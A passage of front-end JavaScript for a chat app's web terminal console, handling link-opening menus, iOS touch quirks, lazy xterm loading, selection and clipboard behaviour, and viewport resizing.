          activate: (ev, uri) => onOpen(ev, uri),
        });
      }
      cb(links.length ? links : undefined);
    },
  };
}
// [CONSOLE-LINKS-END]

// [CONSOLE-LINK-TARGET-START]
// WHERE a URL in the console opens. There are two browsers now — this device's
// own, and aish's remote Chrome, the one that screenshots a page and is signed
// in to sites — and which is wanted depends on the link, so the tap follows a
// REMEMBERED default and a hold offers the choice.
//
// A hold on the console already means Select mode, so this claims the gesture
// ONLY when it landed on a URL (L5 — a recognizer states what it decided the
// touch is). Everywhere else the hold is exactly what it always was.
//
// The default is per DEVICE on purpose. "Your browser" is a different browser on
// the phone than on the Mac, while the aish browser is one shared Chrome — so
// this is a fact about the screen it was set on, not about the owner, and it is
// the one shape of local state that is not a second copy of something shared.
const CONSOLE_LINK_TARGET_KEY = "aish-console-link-target";
const CONSOLE_LINK_HINT_KEY = "aish-console-link-hint";
let consoleLinkMenuUrl = ""; // the URL the open menu is about
let consoleFocusReturn = false; // the terminal was being typed into when the browser took over

// THE MENU DOES NOT ACT UNTIL THE GESTURE THAT RAISED IT IS OVER.
//
// It opens while the finger is still DOWN, and the lift arrives as a synthesised
// click on whatever is under that finger — the scrim, or a row of the menu
// itself where it is clamped up near the bottom of the screen. WebKit
// synthesises that click only for a touch that did not MOVE, which is precisely
// this gesture: the owner reported the menu vanishing the moment he let go, and
// surviving only when he jiggled his finger while holding.
//
// `preventDefault` on touchend is the textbook fix and is still applied, but it
// is not sufficient on a real iPhone (touchend is not always cancelable), and
// nothing here should depend on WHICH event a platform decides to send. So the
// menu simply refuses every dismissal and every choice until it is armed, which
// the end of the touch does. `CONSOLE_LINK_MENU_LOST_MS` is the backstop for a
// touch whose end never arrives — a stuck menu is worse than a slow one.
// And a WINDOW is not enough either, which the owner found next: with the
// keyboard SHOWN the menu behaved, with it hidden the hold still dismissed
// itself. That split is the tell — iOS spends the lift's click on dismissing
// the keyboard when there is one, so the click only reaches the page when there
// is not, and when it does reach it, it can arrive well after any window short
// enough to keep the menu responsive.
//
// So the lift's click is identified by WHERE it lands rather than by when: it
// is at the point the finger was, and there is exactly ONE of it. It is
// swallowed once, whenever it turns up; `CONSOLE_LINK_MENU_STRAY_MS` only stops
// the expectation lingering into a later, deliberate tap on the same spot.
// Everything else stays instantly answerable, which a long arming delay would
// have cost.
const CONSOLE_LINK_MENU_ARM_MS = 400;
const CONSOLE_LINK_MENU_LOST_MS = 1500;
const CONSOLE_LINK_MENU_STRAY_MS = 1500;
const CONSOLE_LINK_MENU_SLOP = 28; // px around the hold point the lift can land in
let consoleLinkMenuArmed = false;
let consoleLinkMenuArmTimer = 0;
let consoleLinkMenuStray = null; // {x, y, until} — the lift's click, still owed

function armConsoleLinkMenu(delay) {
  clearTimeout(consoleLinkMenuArmTimer);
  if (!delay) { consoleLinkMenuArmed = true; return; }
  consoleLinkMenuArmTimer = setTimeout(() => { consoleLinkMenuArmed = true; }, delay);
}

function disarmConsoleLinkMenu() {
  consoleLinkMenuArmed = false;
  armConsoleLinkMenu(CONSOLE_LINK_MENU_LOST_MS);
}

/** Called by the console's touch handler when the hold that raised the menu
 *  ends, with the point it was held at — the lift's own click is still owed. */
function consoleHoldEnded(x, y) {
  consoleLinkMenuStray = { x, y, until: Date.now() + CONSOLE_LINK_MENU_STRAY_MS };
  armConsoleLinkMenu(CONSOLE_LINK_MENU_ARM_MS);
}

/** Is this click the tail of the hold that opened the menu, rather than an
 *  answer to it? One-shot: the lift owes exactly one click, so consuming it
 *  hands the next one — a real tap, at the same spot or not — straight through. */
function consoleLinkMenuStrayClick(x, y) {
  const stray = consoleLinkMenuStray;
  if (!stray) return false;
  if (Date.now() > stray.until) { consoleLinkMenuStray = null; return false; }
  if (Math.abs(x - stray.x) > CONSOLE_LINK_MENU_SLOP) return false;
  if (Math.abs(y - stray.y) > CONSOLE_LINK_MENU_SLOP) return false;
  consoleLinkMenuStray = null;
  return true;
}

function consoleLinkMenuReady() {
  return consoleLinkMenuArmed;
}

function consoleLinkTarget() {
  try {
    return localStorage.getItem(CONSOLE_LINK_TARGET_KEY) === "aish" ? "aish" : "system";
  } catch (e) {
    return "system"; // no storage (private mode) → the browser you came from
  }
}

function setConsoleLinkTarget(target) {
  try {
    localStorage.setItem(CONSOLE_LINK_TARGET_KEY, target === "aish" ? "aish" : "system");
  } catch (e) { /* the menu still reads back what it just set */ }
  const state = $("clink-default-state");
  if (state) state.textContent = target === "aish" ? "aish browser" : "your browser";
}

// Which terminal cell a screen point sits on — 1-based, and in BUFFER rows,
// which is what provideLinks is asked in. xterm lays its rows out as a uniform
// grid inside .xterm-screen, so this needs no private API and no per-row
// elements; that is also what makes it testable with no layout engine.
function consoleCellAt(term, screen, x, y) {
  if (!term || !screen || !term.cols || !term.rows) return null;
  const box = (screen.querySelector && screen.querySelector(".xterm-screen")) || screen;
  const r = box.getBoundingClientRect();
  if (!r || !r.width || !r.height) return null;
  if (x < r.left || x >= r.right || y < r.top || y >= r.bottom) return null;
  const buf = term.buffer && term.buffer.active;
  return {
    x: Math.floor((x - r.left) / (r.width / term.cols)) + 1,
    y: ((buf && buf.viewportY) || 0) + Math.floor((y - r.top) / (r.height / term.rows)) + 1,
  };
}

// The URL under a point, or null. It asks the SAME provider the tap goes
// through, so the menu can never disagree with the tap about where a link
// starts and ends — including one joined back together across wrapped rows,
// where a second implementation would offer the fragment on the row pressed.
function consoleLinkAt(term, screen, x, y) {
  const cell = consoleCellAt(term, screen, x, y);
  if (!cell) return null;
  let found = null;
  try {
    consoleLinkProvider(term, () => {}).provideLinks(cell.y, (links) => {
      for (const link of links || []) {
        const r = link.range;
        if (cell.y < r.start.y || cell.y > r.end.y) continue;
        if (cell.y === r.start.y && cell.x < r.start.x) continue;
        if (cell.y === r.end.y && cell.x > r.end.x) continue;
        found = link.text;
      }
    });
  } catch (e) {
    return null; // a hit test that throws must leave the hold meaning Select
  }
  return found;
}

function consoleLinkMenuOpen() {
  const menu = $("clink-menu");
  return Boolean(menu && !menu.hidden);
}

// The ONE place a console URL is opened (L1). `target` is an explicit choice
// from the menu; without it the remembered default decides.
function openConsoleLink(url, target) {
  // A hold that opened the menu is followed by the lift's SYNTHESISED CLICK on
  // the link underneath — which would open it in the default browser behind the
  // menu still asking where to open it. An explicit choice is never refused.
  if (!target && consoleLinkMenuOpen()) return null;
  if (!url) return null;
  const where = target === "aish" || target === "system" ? target : consoleLinkTarget();
  closeConsoleLinkMenu();
  if (where === "aish") {
    // The console STAYS, and the browser opens OVER it: style.css raises the
    // sheet and its backdrop above the overlay while `body.console-open`.
    // Closing the browser therefore shows the terminal again — still running
    // the command whose link you held, which for a sign-in is the whole point:
    // you come back to the prompt that is waiting for the code.
    //
    // xterm's helper textarea keeps the keystrokes otherwise, so a URL typed
    // into the browser's address bar would land in the terminal. Whether it
    // HAD focus is remembered, so the console gets it back only if it was
    // where you were typing — a phone with the keyboard down does not want it
    // summoned on the way out.
    const ta = consoleTerminalTextarea();
    consoleFocusReturn = Boolean(ta && document.activeElement === ta);
    if (ta) ta.blur();
    openBrowserView(url);
  } else {
    window.open(url, "_blank", "noopener");
  }
  // Only a TAP is told about the hold. An explicit target came from the menu,
  // whose existence is the thing the hint is for.
  if (!target) hintConsoleLinkHold();
  return where;
}

// Holding a link is not a gesture anyone would guess at, and there is no widget
// to advertise it (the console's own rule: a gesture over a widget). So it is
// said ONCE, on the first console link this device ever opens.
function hintConsoleLinkHold() {
  try {
    if (localStorage.getItem(CONSOLE_LINK_HINT_KEY)) return;
    localStorage.setItem(CONSOLE_LINK_HINT_KEY, "1");
  } catch (e) {
    return; // no storage → no way to say it once, so don't say it at all
  }
  showToast("hold a link to choose where it opens");
}

// Give the terminal the keyboard back when the browser over it goes away —
// only if it was the thing being typed into. Hung off `bvEndIfOpen`, the one
// funnel every dismissal of that sheet already goes through (the BROWSER-VIEW
// end fence), rather than off the Close button alone.
function restoreConsoleFocus() {
  if (!consoleFocusReturn) return;
  consoleFocusReturn = false;
  if (consoleOpen && consoleTerm) consoleTerm.focus();
}

function closeConsoleLinkMenu() {
  const menu = $("clink-menu");
  const scrim = $("clink-scrim");
  if (menu) menu.hidden = true;
  if (scrim) scrim.hidden = true;
  clearTimeout(consoleLinkMenuArmTimer);
  consoleLinkMenuArmed = false;
  consoleLinkMenuStray = null;
}

// Anchored at the finger, clamped inside the viewport. The URL is set as TEXT:
// it came out of a shell's output and is nobody's markup.
function openConsoleLinkMenu(url, x, y) {
  const menu = $("clink-menu");
  if (!menu) return;
  consoleLinkMenuUrl = url;
  const label = $("clink-url");
  if (label) label.textContent = url;
  setConsoleLinkTarget(consoleLinkTarget()); // paint the current default on the toggle
  const scrim = $("clink-scrim");
  if (scrim) scrim.hidden = false;
  menu.style.visibility = "hidden"; // measure before placing, as the ＋ menu does
  menu.hidden = false;
  const w = menu.offsetWidth || 240;
  const h = menu.offsetHeight || 210;
  const vw = window.innerWidth || w + 16;
  const vh = window.innerHeight || h + 16;
  menu.style.left = `${Math.max(8, Math.min(x - w / 2, vw - w - 8))}px`;
  menu.style.top = `${Math.max(8, Math.min(y + 14, vh - h - 8))}px`;
  menu.style.visibility = "";
  // Usable at once for a caller with no gesture still in flight (a desktop
  // right-click). The touch path disarms straight after — see consoleHoldAt.
  armConsoleLinkMenu(0);
}

// What a stationary hold MEANS, decided in one place: the link menu when it
// landed on a URL, otherwise the Select mode the console has always had. The
// caller keeps ownership of Select mode, so this can never half-enter it.
function consoleHoldAt(term, screen, x, y) {
  const url = consoleLinkAt(term, screen, x, y);
  if (!url) return "select";
  openConsoleLinkMenu(url, x, y);
  disarmConsoleLinkMenu(); // the finger is still down; its lift is not a choice
  return "link";
}
// [CONSOLE-LINK-TARGET-END]

// Both refuse the tail of the hold that opened the menu — the lift's own click,
// wherever it lands and whenever it turns up — and anything at all until the
// gesture is over.
$("clink-scrim").onclick = (e) => {
  if (consoleLinkMenuStrayClick(e.clientX, e.clientY)) return;
  if (consoleLinkMenuReady()) closeConsoleLinkMenu();
};
$("clink-menu").addEventListener("click", (e) => {
  const item = e.target.closest(".menu-item");
  if (!item) return;
  if (consoleLinkMenuStrayClick(e.clientX, e.clientY)) return;
  if (!consoleLinkMenuReady()) return;
  switch (item.dataset.act) {
    case "aish": openConsoleLink(consoleLinkMenuUrl, "aish"); break;
    case "system": openConsoleLink(consoleLinkMenuUrl, "system"); break;
    case "copy": {
      const url = consoleLinkMenuUrl;
      closeConsoleLinkMenu();
      copyText(url).then((ok) => showToast(ok ? "copied" : "copy blocked"));
      break;
    }
    // Changing the default is its OWN row and stays open showing its new state:
    // a menu that silently rewrote the tap default as a side effect of one
    // choice would send every later tap somewhere nobody asked it to go.
    case "default":
      setConsoleLinkTarget(consoleLinkTarget() === "aish" ? "system" : "aish");
      break;
  }
});

// Desktop: right-click ON a link offers the same choice. Off a link the browser
// keeps its own menu — xterm rows are plain text, so nothing is taken away.
$("pty-screen").addEventListener("contextmenu", (e) => {
  if (!consoleOpen || !consoleTerm) return;
  const url = consoleLinkAt(consoleTerm, $("pty-screen"), e.clientX, e.clientY);
  if (!url) return;
  e.preventDefault();
  openConsoleLinkMenu(url, e.clientX, e.clientY);
});

// Reflow to the current overlay size and tell the server (TIOCSWINSZ), so the
// program wraps where xterm shows it.
function consoleFitAndResize() {
  if (!consoleOpen || !consoleFit || !consoleTerm) return;
  try { consoleFit.fit(); } catch (e) { /* container not laid out yet */ }
  send({ type: "console_resize", cols: consoleTerm.cols, rows: consoleTerm.rows });
}

// Toggle the Quake console: open if hidden, hide if shown. The single entry
// point for the top-bar icon, the ＋-menu item, and the Ctrl/Cmd+\ shortcut.
function toggleConsole() {
  if (consoleOpen) { hideConsole(); return; }
  openConsole();
}

// [XTERM-LAZY-START]
// xterm.js (~285 KB) is the terminal emulator — needed ONLY when the console
// opens, which most sessions never do. Keeping it off the boot path is the big
// half of the white-screen fix (#180): it no longer downloads, parses, or
// executes before the first chat can paint. These assets are loaded on demand
// the first time the console opens, stamped with the page rev so a device
// caches them immutably and a deploy busts them (the old static <script> tags
// were unversioned — a known stale-after-update gap).
function xtermAssetUrls(base, rev) {
  const v = rev ? `?v=${rev}` : "";
  return {
    css: `${base}vendor/xterm.css${v}`,
    js: [`${base}vendor/xterm.js${v}`, `${base}vendor/xterm-addon-fit.js${v}`],
  };
}

let xtermReady = null; // memoized: load at most once per page
function ensureXterm() {
  if (window.Terminal && window.FitAddon) return Promise.resolve();
  if (xtermReady) return xtermReady;
  const urls = xtermAssetUrls(BASE, PAGE_REV);
  if (!document.querySelector('link[data-xterm-css]')) {
    const link = document.createElement("link");
    link.rel = "stylesheet";
    link.href = urls.css;
    link.dataset.xtermCss = "1";
    document.head.appendChild(link);
  }
  const loadScript = (src) =>
    new Promise((resolve, reject) => {
      const s = document.createElement("script");
      s.src = src;
      s.onload = resolve;
      s.onerror = () => reject(new Error(`failed to load ${src}`));
      document.head.appendChild(s);
    });
  // Sequential: the fit addon references the Terminal global from xterm.js.
  xtermReady = urls.js
    .reduce((chain, src) => chain.then(() => loadScript(src)), Promise.resolve())
    .catch((err) => {
      xtermReady = null; // let a later open retry a transient failure
      throw err;
    });
  return xtermReady;
}
// [XTERM-LAZY-END]

async function openConsole() {
  closeSheets();
  // Attach is requested LAST, once the terminal exists (see the send at the end
  // of this function). Sending console_open up here raced the server's
  // console_started reply — the ONLY source of the real cwd/command label — ahead
  // of consoleTerm being built; onConsoleStarted drops any event that lands before
  // the terminal exists, so the reply was lost and "attaching…" sat over a working
  // console forever. The lazy-xterm await widened that window. Building the
  // terminal before requesting attach closes the race at its root (the
  // consoleStartedSeen guard below is now just belt-and-suspenders). Here we only
  // CHECK the socket is live — no send yet.
  if (!ws || ws.readyState !== WebSocket.OPEN) {
    showToast("not connected — reconnecting…");
    return;
  }
  if (consoleOpen) return; // already showing (e.g. a reconnect reattach)
  // BELOW the early returns, deliberately: the flag's invariant is "false only
  // while an open is in progress", and a call that opens nothing starts no open.
  // Armed above, a no-op call (already open, or no socket) disarmed the guard
  // and never re-armed it — console_started fires once per open, so from then on
  // any provisional write could clobber a real label permanently (#181).
  consoleStartedSeen = false; // a new open: no real label for it yet
  if (location.hash !== "#console") history.replaceState(null, "", "#console"); // deep-link: survives reload/restart
  $("pty-overlay").hidden = false;
  // Freeze the page behind the overlay at its current scroll offset (iOS: a
  // position:fixed body is the only reliable lock; restored on close).
  consoleLockY = window.scrollY || 0;
  document.body.style.top = `-${consoleLockY}px`;
  document.body.classList.add("console-open");
  $("pty-share").hidden = true;
  setProvisionalConsoleStatus("attaching…");

  const screen = $("pty-screen");
  screen.textContent = "";
  // First open on this page loads the emulator (lazy — see ensureXterm). A
  // reopen resolves instantly. If it fails (offline mid-open), surface it and
  // leave the overlay recoverable rather than throwing into a half-open state.
  if (!window.Terminal || !window.FitAddon) {
    setProvisionalConsoleStatus(CONSOLE_LOADING);
    try { await ensureXterm(); }
    catch { setConsoleStatus("couldn't load the terminal — check your connection"); return; }
    if (!consoleOpen && $("pty-overlay").hidden) return; // closed while loading
    // Emulator ready: drop the loading text — unless console_started has since
    // landed with the real label, which the guard inside this helper honours.
    setProvisionalConsoleStatus("attaching…");
  }
  consoleTerm = new Terminal({
    cursorBlink: true,
    // The config-served mono font (aish-mono) if present, else system mono —
    // the same var(--mono) stack the code blocks and command output use.
    fontFamily: '"aish-mono", ui-monospace, SFMono-Regular, "SF Mono", Menlo, Consolas, monospace',
    fontSize: consoleFontSize,
    scrollback: 5000,
    // Mouse reporting is forwarded to the program when it asks for it (tmux/vim
    // mouse mode), so a swipe scrolls the app's panes; otherwise the touch
    // scrolls xterm's own scrollback.
    theme: CATPPUCCIN_MOCHA,
    // [CONSOLE-FORCED-SELECTION-START] While a program owns the mouse (Claude Code's
    // fullscreen TUI, tmux, vim) a plain drag is ITS selection; the terminal's own
    // selection needs a modifier, as in every native terminal. xterm.js's Mac
    // branch is Option+drag and is OFF by default (Shift+drag elsewhere is always
    // on), so on a Mac there was no way to select text at all once Claude took
    // the mouse. The cost is Option-drag column selection, which nobody asked for.
    macOptionClickForcesSelection: true,
    // Without this an Option+CLICK (a forced selection that never moved) makes
    // xterm "move the cursor" by sending arrow keys to the program.
    altClickMovesCursor: false,
    // [CONSOLE-FORCED-SELECTION-END]
  });
  consoleFit = new FitAddon.FitAddon();
  consoleTerm.loadAddon(consoleFit);
  // Clickable URLs (#148/#153): auth CLIs print a login URL that wraps across
  // rows. xterm's own web-links addon only rejoins rows it sees as soft-wrapped
  // (isWrapped) — but our console runs inside tmux, which repaints its pane with
  // absolute cursor moves, so a wrapped URL arrives as SEPARATE, non-wrapped
  // rows the addon can't join. consoleLinkProvider joins by GEOMETRY instead.
  // A tap opens it wherever this device has been told to open links — see
  // [CONSOLE-LINK-TARGET], which also owns the hold that offers the choice.
  consoleTerm.registerLinkProvider(
    consoleLinkProvider(consoleTerm, (event, uri) => openConsoleLink(uri))
  );
  // Clipboard bridge (#153): with tmux `set-clipboard on`, a copy on the REMOTE
  // terminal (a mouse-drag selection, `y` in copy-mode, vim, …) emits an OSC 52
  // sequence carrying the text. xterm.js ignores OSC 52 by default; handle it and
  // write the decoded text to the LOCAL desktop clipboard. A "?" payload is a
  // clipboard-READ request — we never answer it (don't leak the clipboard back).
  consoleTerm.parser.registerOscHandler(52, (data) => {
    const text = oscClipboardText(data);
    if (text) {
      // Stash it so the Copy button can grab it within a real tap, then TRY an
      // immediate write — succeeds on desktop; on iOS (no user gesture here) it
      // fails, so tell the user to tap Copy, which does have the gesture.
      lastConsoleClip = text;
      copyText(text).then((ok) =>
        showToast(ok ? "copied to clipboard" : "selection ready — tap Copy to grab it"));
    }
    return true;
  });
  consoleTerm.open(screen);
  // Focus guard: while Select mode is on, the terminal textarea must stay
  // BLURRED (keyboard down) or the document selection won't stick. xterm
  // re-focuses its textarea on every touch (its mousedown handler), so a
  // one-time blur loses the race — the keyboard springs back. Re-blur on any
  // focus while selecting; harmless (and inactive) the rest of the time.
  const _selTa = consoleTerminalTextarea();
  if (_selTa) {
    _selTa.addEventListener("focus", () => {
      if (!consoleSelectMode) return;
      _selTa.blur();
      setTimeout(() => { if (consoleSelectMode && document.activeElement === _selTa) _selTa.blur(); }, 0);
    });
  }
  // THE input path; the model never reaches it. The sticky Ctrl chip (#148):
  // while "armed" or "locked" the next single char is sent as its control code
  // (Ctrl-A tmux prefix, Ctrl-F page down, …); "armed" is one-shot (disarms
  // after the key), "locked" persists until the chip is tapped again.
  consoleTerm.onData((data) => {
    if (consoleCtrlMode !== "off" && data.length === 1) {
      const c = data.toUpperCase().charCodeAt(0);
      if (c >= 64 && c <= 95) data = String.fromCharCode(c & 0x1f); // ^@ .. ^_
      if (consoleCtrlMode === "armed") setConsoleCtrlMode("off"); // one-shot
    }
    consoleSend(data);
  });
  // Hardware Esc HIDES the overlay (#143) instead of going to the program; the
  // on-screen "esc" chip still sends \x1b. Returning false stops xterm from
  // handling the key (and lets it bubble to the global Esc handler too).
  consoleTerm.attachCustomKeyEventHandler((e) => {
    if (e.type !== "keydown") return true;
    // Esc is a REAL terminal key here (vim/tmux/less) — let xterm send it to the
    // PTY; the console is closed via its button or its chord, never Esc.
    // stopPropagation on the chord so the document handler doesn't re-toggle
    // the console open right after we close it.
    if (consoleChord(e)) { e.preventDefault(); e.stopPropagation(); hideConsole(); input.focus(); return false; }
    // Cmd/Ctrl+Shift+C to copy the xterm selection — never plain Ctrl+C (that's
    // SIGINT to the program). Cmd (meta) alone works too on macOS. Paste is NOT
    // intercepted: xterm handles the browser paste event natively, and grabbing
    // it here too pasted the text twice (#153).
    const copyCombo = (e.metaKey && !e.ctrlKey) || (e.ctrlKey && e.shiftKey);
    if (copyCombo && (e.key === "c" || e.key === "C")) { consoleCopy(); return false; }
    return true;
  });
  consoleTerm.onSelectionChange(() => {
    $("pty-share").hidden = !(consoleTerm && consoleTerm.getSelection().trim());
  });
  consoleOpen = true;
  // Terminal is fully built and its handlers wired — NOW request attach. The
  // server's console_started/console_out replies can only arrive after this, so
  // consoleTerm is guaranteed present when onConsoleStarted runs and the real
  // label always lands (fixing the stuck "attaching…"). On a reconnect the
  // re-attach is sent from onHello instead, where the terminal already exists.
  send({ type: "console_open" });
  lastConsoleSpawn = Date.now();
  consoleReflowViewport();
  requestAnimationFrame(consoleReflowViewport); // once the overlay has laid out
  setTimeout(consoleReflowViewport, 120); // and after the mobile keyboard settles
  // A webfont (the optional PragmataPro) loads async; xterm measures cell size at
  // open, so refit once it's ready or the grid is sized to the fallback metrics.
  if (document.fonts && document.fonts.load) {
    document.fonts.load(`16px "aish-mono"`).then(
      () => { if (consoleOpen) consoleReflowViewport(); }, () => {});
  }
  consoleTerm.focus();
  // First console open of this page load: if an unsent dictation survived the
  // reload (app update, PWA relaunch), bring the pad back with it — without
  // starting the mic. Once consumed, later opens leave the pad closed unless
  // you ask for it; the draft is still restored when you do open it.
  if (padRestorePending) {
    padRestorePending = false;
    if (padDraft()) openConsolePad(false);
  }
}

// [CONSOLE-SELECTION-GUARD-START]
// A forced (Option+drag) selection under mouse reporting dies the instant the
// button comes up: xterm clears any selection on USER INPUT, and with the
// program owning the mouse the release — and, in any-event mode, every pointer
// motion after it — is forwarded to the program as input. Measured: the
// selection model fills during the drag and is null after mouseup. Two
// capture-phase listeners on the screen keep it alive with public API only:
// the release is let through (an unpaired release is harmless to the program)
// and the selection is put back from a snapshot taken just before; a motion
// with no button down while text is selected is stopped before xterm forwards
// it (the program loses hover while a selection stands — a plain click, which is
// forwarded, clears it as in any terminal).

// xterm's selection as a select(column, row, length) call: start to end in
// reading order across `cols`-wide rows. Null when there is nothing to restore.
function consoleSelectionSpan(position, cols) {
  if (!position || !position.start || !position.end) return null;
  const { start, end } = position;
  const length = (end.y - start.y) * cols + (end.x - start.x);
  if (length <= 0) return null;
  return { column: start.x, row: start.y, length };
}

// Should a pointer motion be kept from the program? Only one that is not part
// of a drag (no button down) while a selection stands — forwarding it would be
// the user input that clears the selection.
function consoleMotionStaysLocal(buttons, hasSelection) {
  return hasSelection && buttons === 0;
}
// [CONSOLE-SELECTION-GUARD-END]

// Wired ONCE on the persistent #pty-screen and the document, against whichever
// Terminal is current (like the touch handlers below): a per-Terminal wiring
// would need an unwire at dispose, and xterm's public Terminal has no onDispose.
(() => {
  document.addEventListener("mouseup", () => {
    const term = consoleTerm;
    if (!consoleOpen || !term || !term.hasSelection()) return;
    // The drag may end anywhere — over the key row, the header, past the overlay —
    // and xterm itself listens on the document, so the snapshot must too. The
    // span is computed here, in the same tick, so a resize cannot skew it.
    const span = consoleSelectionSpan(term.getSelectionPosition(), term.cols);
    if (!span) return;
    // Dispatch is synchronous: every xterm listener (including its document-level
    // one that forwards the release and clears) has run by the time this fires.
    // A synchronous restore here would be cleared again by them.
    setTimeout(() => {
      if (consoleTerm === term && !term.hasSelection()) term.select(span.column, span.row, span.length);
    }, 0);
  }, true);
  $("pty-screen").addEventListener("mousemove", (e) => {
    const term = consoleTerm;
    if (term && consoleMotionStaysLocal(e.buttons, term.hasSelection())) e.stopPropagation();
  }, true);
})();

// Hide/detach the overlay — the console keeps running server-side (reopening
// shows current state). Tells the server to stop fanning output at us.
function hideConsole() {
  if (!consoleOpen) return;
  if (padOpen()) closeConsolePad(); // never leave the mic live behind a hidden overlay
  closeConsoleLinkMenu(); // it is raised over the console; it goes with it
  consoleOpen = false;
  send({ type: "console_close" });
  if (location.hash === "#console") history.replaceState(null, "", location.pathname + location.search);
  const ov = $("pty-overlay");
  ov.hidden = true;
  document.body.classList.remove("console-open");
  document.body.style.top = "";
  window.scrollTo(0, consoleLockY || 0); // restore the page scroll we froze
  ov.style.height = ""; ov.style.top = ""; ov.style.paddingBottom = ""; // drop viewport-fit inline styles
  $("pty-share").hidden = true;
  setConsoleCtrlMode("off");
  if (consoleSelectMode) setConsoleSelectMode(false);
  if (consoleTerm) { consoleTerm.dispose(); consoleTerm = null; consoleFit = null; }
}

function onConsoleStarted(event) {
  if (!consoleOpen || !consoleTerm) return;
  consoleTerm.reset();
  consoleStartedSeen = true; // the real label has landed; stop writing placeholders
  // Header shows the console's identity (e.g. "tmux · aish-console"), NOT a cwd.
  // The server only knows the DEFAULT session's workspace, not the tmux pane's
  // real directory, so on a reattach the old cwd label read ~/aish while the
  // shell was elsewhere — and it went stale the moment you cd'd anyway. The
  // terminal's own prompt is the live, correct source of the cwd.
  setConsoleStatus(event.command);
  consoleFitAndResize();
}

function onConsoleOut(data) {
  if (consoleTerm) consoleTerm.write(data);
}

function onConsoleExit(code) {
  if (!consoleOpen) return; // overlay already hidden — nothing to do
  // The shell/tmux ended (the user typed `exit`, or detached). Respawn in place
  // so they don't have to close & reopen — `tmux new-session -A` reattaches a
  // surviving session (detach) or starts a fresh one (exit). Guard a crash-loop:
  // if it dies again almost immediately, stop and leave the message up.
  if (Date.now() - lastConsoleSpawn < 1500) {
    setConsoleStatus(`exited (${code}) — tap the console button to retry`, true);
    if (consoleTerm) { consoleTerm.dispose(); consoleTerm = null; consoleFit = null; }
    consoleOpen = false;
    return;
  }
  if (consoleTerm) { consoleTerm.dispose(); consoleTerm = null; consoleFit = null; }
  consoleOpen = false; // let openConsole() run its full attach path again
  openConsole();
}

// Wire the overlay's controls once at load. Share sends the xterm SELECTION to
// the chat as model context (the only path from the terminal to the model, and
// only on this explicit user action — see onSelectionChange for the button's
// visibility).
$("pty-close").onclick = () => hideConsole();
$("pty-font-dec").onclick = () => consoleFontStep(-1);
$("pty-font-inc").onclick = () => consoleFontStep(1);
// The contextual Copy button in the console header: it appears only when text
// is selected, so it copies THAT selection (never "all"), then clears it and
// leaves Select mode. Handled on POINTERDOWN with preventDefault: tapping a
// button otherwise collapses the current selection before a click handler runs,
// so we'd read nothing (and neither copy nor exit). preventDefault keeps the
// selection intact, and pointerdown is still a user gesture for the clipboard.
$("pty-share").addEventListener("pointerdown", (e) => {
  e.preventDefault();
  const sel = consoleSelectionText().trim();
  if (sel) copyText(sel).then((ok) => showToast(ok ? "copied" : "copy blocked"));
  else showToast("nothing selected");
  if (window.getSelection) window.getSelection().removeAllRanges();
  if (consoleSelectMode) setConsoleSelectMode(false); // always leave Select mode
  $("pty-share").hidden = true;
});
// Native (touch) selection changes don't fire xterm's onSelectionChange, so
// mirror the Copy button's visibility off the document selection too — checking
// the combined state so a collapsed native selection hides it (unless xterm
// still holds one from a desktop mouse drag).
document.addEventListener("selectionchange", () => {
  if (!consoleOpen) return;
  $("pty-share").hidden = !consoleSelectionText().trim();
});

document.querySelector(".pty-keys").addEventListener("click", (e) => {
  const btn = e.target.closest("button[data-key]");
  if (!btn) return;
  consoleKeyFeedback(btn); // blink + haptic so a tap registers without key travel
  if (btn.dataset.key === "kb") { consoleToggleKeyboard(); return; }
  if (btn.dataset.key === "ctrl") {
    const now = Date.now();
    if (now - lastCtrlTap < 350) setConsoleCtrlMode("locked"); // double-tap → lock Ctrl
    else setConsoleCtrlMode(consoleCtrlMode === "off" ? "armed" : "off"); // tap: arm / unlock
    lastCtrlTap = now;
    if (consoleTerm) consoleTerm.focus();
    return;
  }
  if (btn.dataset.key === "select") { setConsoleSelectMode(!consoleSelectMode); return; }
  if (btn.dataset.key === "copy") { consoleCopy(); return; }
  if (btn.dataset.key === "paste") { consolePaste(); return; }
  const CTRL = { tab: "\t", esc: "\x1b" }; // arrows: the drag pad below
  const seq = CTRL[btn.dataset.key];
  if (seq != null) consoleSend(seq);
  if (consoleTerm) consoleTerm.focus();
});

// Keep the overlay inside the VISIBLE viewport and refit xterm on any viewport
// change — the iOS soft keyboard show/hide fires visualViewport resize (not
// window resize), and a fixed element does not shrink above the keyboard on its
// own, so without this the keys row hides behind the keyboard and the terminal
// keeps its old cols/rows. Rotation comes through window resize/orientationchange.
function consoleReflowViewport() {
  if (!consoleOpen) return;
  // A browser opened OVER the console owns the screen and the keyboard while it
  // is up. Reflowing here would resize the remote PTY (TIOCSWINSZ) to whatever
  // the browser's own keyboard left — repainting a program behind a sheet
  // nobody is looking through, for a keyboard that is not its.
  if (!$("browser-sheet").hidden) return;
  const ov = $("pty-overlay");
  if (window.visualViewport) {
    ov.style.height = `${visualViewport.height}px`;
    // Pin to the top — the body is already frozen (body.console-open). Do NOT
    // follow visualViewport.offsetTop: a swipe rubber-bands the visual viewport
    // and, tracking offsetTop, the whole overlay slid down as if scrolling (the
    // arrow-drag "console goes down" bug). offsetTop is ~0 with the body fixed.
    ov.style.top = "0px";
    // The keyboard already covers the home-indicator safe area, so drop the
    // overlay's bottom inset while it's up — otherwise it renders as a dead
    // black gap between the key row and the keyboard (#151). Restored (「」) when
    // the keyboard is down so the keys still clear the home indicator.
    const kbUp = visualViewport.height < window.innerHeight - 80;
    ov.style.paddingBottom = kbUp ? "0px" : "";
  }
  if (padOpen()) resizePadInput(); // the pad's max height follows the visible viewport
  consoleFitAndResize();
}
window.addEventListener("resize", consoleReflowViewport);
window.addEventListener("orientationchange", () => setTimeout(consoleReflowViewport, 250));
if (window.visualViewport) {
  visualViewport.addEventListener("resize", consoleReflowViewport);
  visualViewport.addEventListener("scroll", consoleReflowViewport);
}
// Block browser pinch-zoom (#148): the font A-/A+ resize the terminal instead of
// zooming the page. The viewport meta covers standalone PWAs; this catches the
// iOS Safari pinch gesture it sometimes ignores. Double-tap zoom is handled by
// the viewport meta / touch-action.
document.addEventListener("gesturestart", (e) => e.preventDefault());
document.addEventListener("gesturechange", (e) => e.preventDefault());

// iOS terminal scroll: a touch swipe doesn't scroll xterm on its own, so
// translate it into a real WHEEL event and let xterm handle it EXACTLY like the
// desktop mouse wheel — scrollback in normal mode, and forwarded as mouse-wheel
// to the program (tmux / vim / less) when it has mouse mode on. preventDefault
